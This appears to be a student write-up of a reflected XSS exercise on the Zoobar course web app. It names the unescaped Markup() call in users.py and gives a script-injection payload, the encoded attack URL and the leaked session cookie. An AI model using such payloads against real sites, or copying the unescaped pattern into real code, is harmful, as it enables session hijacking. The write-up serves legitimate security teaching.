# XSS Implementation - Exercise 1: Remote Execution

## Objective
The goal was to craft a URL that, when accessed by a logged-in Zoobar user, executes arbitrary JavaScript in their browser to display their cookies. This is a Reflected Cross-Site Scripting (XSS) attack.

## Vulnerability Analysis
The vulnerability was found in `zoobar/users.py`. The `user` query parameter was being captured and rendered directly into the `users.html` template using `Markup(request.args.get('user', ''))` without proper sanitization or escaping.

### Affected Code (`zoobar/users.py`):
```python
args['req_user'] = Markup(request.args.get('user', ''))
```

### Template Context (`zoobar/templates/users.html`):
```html
<input type="text" name="user" value="{{ req_user }}" size=10>
```

## Exploit Construction
By providing a specifically crafted string for the `user` parameter, we can break out of the HTML attribute and inject a script tag.

**Payload:** `"><script>alert(document.cookie)</script>`

- `">`: Closes the `value` attribute and the `<input>` tag.
- `<script>alert(document.cookie)</script>`: Injects the malicious JavaScript.

## Final URL
The URL-encoded version of the attack is:
`http://localhost:8080/zoobar/index.cgi/users?user=%22%3E%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E`

## Result
When executed, the browser displayed the session cookie:
`PyZoobarLogin=morad1111#e5b66ce51a6686d69d64e01dbb4796c5`

This confirms that the script was executed in the context of the user's session, successfully leaking the authentication token.
